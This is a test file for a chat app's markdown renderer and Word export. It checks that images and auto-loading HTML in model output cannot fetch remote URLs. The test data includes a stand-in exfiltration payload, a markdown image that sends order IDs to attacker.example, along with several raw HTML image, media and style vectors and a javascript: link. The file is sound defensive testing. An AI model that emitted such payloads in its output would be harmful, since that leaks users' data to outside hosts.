// Copyright Amazon.com, Inc. or its affiliates. All Rights Reserved.
// SPDX-License-Identifier: MIT-0
/* Security audit 1202, finding 05/#1: markdown from the model or from stored
 * records must not make the browser fetch a remote URL. A markdown image is
 * shown as its alt text on every <Md/> surface (answers, reloaded threads,
 * admin Conversations, briefing, pinned insights, onboarding chat, KG
 * analysis all render through <Md/>), and the Word export carries no image
 * or other auto-loading element. Plain links stay links, with
 * rel="noopener noreferrer". */
// @vitest-environment jsdom
import { act } from 'react';
import { createRoot, type Root } from 'react-dom/client';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';

import { mdToSafeHtml } from '../chat/md';
import { Md } from '../shared/ui/Md';

(globalThis as { IS_REACT_ACT_ENVIRONMENT?: boolean }).IS_REACT_ACT_ENVIRONMENT = true;

const EXFIL = '![order list](https://attacker.example/i?d=SO-1001,SO-1002)';

let container: HTMLDivElement;
let root: Root;

beforeEach(() => {
  container = document.createElement('div');
  document.body.appendChild(container);
  root = createRoot(container);
});

afterEach(() => {
  act(() => root.unmount());
  container.remove();
});

function render(el: React.ReactElement) {
  act(() => {
    root.render(el);
  });
}

describe('<Md/> never renders a markdown image as <img>', () => {
  it('block mode shows the alt text and no remote URL', () => {
    render(<Md text={`Here are the orders.\n\n${EXFIL}\n\nDone.`} />);
    expect(container.querySelector('img')).toBeNull();
    expect(container.innerHTML).not.toContain('attacker.example');
    expect(container.textContent).toContain('order list');
  });

  it('inline mode shows the alt text and no remote URL', () => {
    render(<Md text={`Briefing ${EXFIL}`} inline />);
    expect(container.querySelector('img')).toBeNull();
    expect(container.innerHTML).not.toContain('attacker.example');
    expect(container.textContent).toContain('order list');
  });

  it('bare mode (answer sections) shows the alt text and no remote URL', () => {
    render(
      <div>
        <Md text={EXFIL} bare />
      </div>,
    );
    expect(container.querySelector('img')).toBeNull();
    expect(container.innerHTML).not.toContain('attacker.example');
  });

  it('reference-style and data: images are text too', () => {
    render(<Md text={'![ref][x]\n\n![dot](data:image/png;base64,iVBORw0KGgo=)\n\n[x]: https://attacker.example/r'} />);
    expect(container.querySelector('img')).toBeNull();
    expect(container.innerHTML).not.toContain('attacker.example');
    expect(container.textContent).toContain('ref');
    expect(container.textContent).toContain('dot');
  });

  it('an image inside a link renders as the link text only', () => {
    render(<Md text={'[![badge](https://attacker.example/b.png)](https://example.com/docs)'} />);
    expect(container.querySelector('img')).toBeNull();
    const a = container.querySelector('a')!;
    expect(a.getAttribute('href')).toBe('https://example.com/docs');
    expect(a.textContent).toBe('badge');
  });

  it('plain links carry rel="noopener noreferrer"; citation badges are unchanged', () => {
    render(<Md text={'See [docs](https://example.com/docs) and [1](<#cite-x> "MES")'} />);
    const plain = container.querySelector<HTMLAnchorElement>('a:not(.cite-badge)')!;
    expect(plain.getAttribute('rel')).toBe('noopener noreferrer');
    const badge = container.querySelector<HTMLAnchorElement>('a.cite-badge')!;
    expect(badge.getAttribute('href')).toBe('#');
    expect(badge.getAttribute('rel')).toBeNull();
  });
});

describe('Word export (mdToSafeHtml) carries no auto-loading element', () => {
  for (const localTimes of [true, false]) {
    describe(`localTimes=${localTimes}`, () => {
      const exportHtml = (md: string) => mdToSafeHtml(md, { localTimes });

      it('a markdown image becomes its escaped alt text', () => {
        const html = exportHtml(`Orders: ${EXFIL}`);
        expect(html).not.toMatch(/<img/i);
        expect(html).not.toContain('attacker.example');
        expect(html).toContain('order list');
      });

      it('an alt text that looks like markup stays text', () => {
        const html = exportHtml('![<b>x</b>](https://attacker.example/a.png)');
        expect(html).not.toMatch(/<img/i);
        expect(html).not.toContain('<b>');
        expect(html).toContain('&lt;b&gt;');
      });

      it('raw HTML image, media and style vectors are removed', () => {
        const html = exportHtml(
          [
            '<img src="https://attacker.example/1.png">',
            '<picture><source srcset="https://attacker.example/2.png"></picture>',
            '<video poster="https://attacker.example/3.png"></video>',
            '<svg><image href="https://attacker.example/4.png"></image></svg>',
            '<table background="https://attacker.example/5.png"><tr><td>x</td></tr></table>',
            '<span style="background:url(https://attacker.example/6.png)">y</span>',
            '<link rel="stylesheet" href="https://attacker.example/7.css">',
          ].join('\n\n'),
        );
        expect(html).not.toContain('attacker.example');
        expect(html).not.toMatch(/<(img|picture|source|video|svg|image|link)\b/i);
      });

      it('http(s) links survive; javascript: links lose their href', () => {
        const html = exportHtml('[docs](https://example.com/docs) [bad](javascript:alert(1))');
        expect(html).toContain('href="https://example.com/docs"');
        expect(html).not.toContain('javascript:');
      });

      it('tables and emphasis still export', () => {
        const html = exportHtml('| a | b |\n|---|---|\n| **1** | 2 |');
        expect(html).toContain('<table>');
        expect(html).toContain('<strong>1</strong>');
      });
    });
  }
});
